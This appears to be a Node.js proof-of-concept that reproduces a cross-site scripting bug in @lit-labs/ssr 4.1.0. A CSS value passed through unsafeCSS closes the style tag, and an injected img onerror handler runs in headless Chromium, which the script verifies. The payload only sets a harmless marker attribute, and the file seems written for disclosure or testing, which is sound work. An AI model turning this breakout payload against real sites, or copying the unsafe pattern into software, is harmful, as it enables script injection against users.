import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";

const nodeModulesDir = process.env.LIT_NODE_MODULES;
if (
  !nodeModulesDir ||
  !existsSync(join(nodeModulesDir, "@lit-labs/ssr/package.json")) ||
  !existsSync(join(nodeModulesDir, "lit/package.json"))
) {
  console.error(
    "Set LIT_NODE_MODULES to a node_modules containing @lit-labs/ssr@4.1.0 and lit@3.3.3",
  );
  process.exit(1);
}
const ssrVersion = JSON.parse(
  readFileSync(join(nodeModulesDir, "@lit-labs/ssr/package.json"), "utf8"),
).version;
const litVersion = JSON.parse(
  readFileSync(join(nodeModulesDir, "lit/package.json"), "utf8"),
).version;
if (ssrVersion !== "4.1.0" || litVersion !== "3.3.3") {
  console.error(
    `Expected @lit-labs/ssr@4.1.0 and lit@3.3.3, found ${ssrVersion} and ${litVersion}`,
  );
  process.exit(1);
}
const chromePath =
  process.env.CHROME_PATH ??
  "/home/ubuntu/.cache/ms-playwright/chromium-1255/chrome-linux64/chrome";
if (!existsSync(chromePath)) {
  console.error(`Chrome binary not found at ${chromePath}`);
  process.exit(1);
}

const lab = mkdtempSync(join(tmpdir(), "lit-ssr-repro-"));
symlinkSync(resolve(nodeModulesDir), join(lab, "node_modules"), "dir");
writeFileSync(
  join(lab, "check.mjs"),
  `import http from "node:http";
import { execFile } from "node:child_process";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { promisify } from "node:util";
import { render } from "@lit-labs/ssr";
import { html, css, LitElement, unsafeCSS } from "lit";

const execFileAsync = promisify(execFile);
const host = "172.31.2.11";
const port = 39631;
const payload = \`</style><img src=x onerror="document.documentElement.setAttribute('data-xss','executed')">\`;

class XWidget extends LitElement {
  static styles = css\`main::after { content: "\${unsafeCSS(payload)}"; }\`;
  render() { return html\`<main>hello</main>\`; }
}
customElements.define("x-widget", XWidget);

const parts = [];
for await (const chunk of render(html\`<x-widget></x-widget>\`)) parts.push(chunk);
const rendered = parts.join("");
const page = \`<!doctype html><meta charset="utf-8"><body>\${rendered}</body>\`;
const server = http.createServer((request, response) => {
  if (request.url === "/") {
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(page);
    return;
  }
  response.writeHead(404, { "content-type": "text/plain" });
  response.end("not found");
});
await new Promise((resolveListen) => server.listen(port, host, resolveListen));
const profile = mkdtempSync(join(tmpdir(), "lit-ssr-chrome-"));
try {
  console.log("@lit-labs/ssr version: ${ssrVersion}");
  console.log("lit version: ${litVersion}");
  console.log(\`HTTP target: http://\${host}:\${port}/\`);
  console.log(\`untrusted CSS value: \${JSON.stringify(payload)}\`);
  console.log(\`rendered HTML sent to browser:\\n\${rendered}\`);
  const { stdout: versionOut } = await execFileAsync("${chromePath}", ["--version"], { encoding: "utf8" });
  const { stdout: dom } = await execFileAsync(
    "${chromePath}",
    [
      "--headless=new",
      "--no-sandbox",
      "--disable-gpu",
      "--disable-dev-shm-usage",
      \`--user-data-dir=\${profile}\`,
      "--virtual-time-budget=3000",
      "--dump-dom",
      \`http://\${host}:\${port}/\`,
    ],
    { encoding: "utf8", maxBuffer: 10 * 1024 * 1024, timeout: 20000 },
  );
  const executed = dom.includes('data-xss="executed"');
  console.log(\`browser: \${versionOut.trim()}\`);
  console.log(\`browser DOM contains data-xss="executed": \${executed}\`);
  console.log(\`browser <html> tag: \${dom.match(/<html[^>]*>/)?.[0] ?? ""}\`);
  if (!executed) throw new Error("expected style breakout to execute");
  console.log("RESULT: raw </style> breaks out of SSR shadow-DOM style and onerror executes in Chromium");
} finally {
  await new Promise((resolveClose) => server.close(resolveClose));
  rmSync(profile, { recursive: true, force: true });
}
`,
);

const child = spawn(process.execPath, [join(lab, "check.mjs")], {
  cwd: lab,
  env: { ...process.env },
  stdio: ["ignore", "pipe", "pipe"],
});
let output = "";
child.stdout.on("data", (chunk) => {
  output += chunk;
});
child.stderr.on("data", (chunk) => {
  output += chunk;
});
const exitCode = await new Promise((resolveExit) => {
  child.once("exit", (code) => resolveExit(code ?? 1));
});
rmSync(lab, { recursive: true, force: true });
process.stdout.write(output);
process.exit(exitCode);
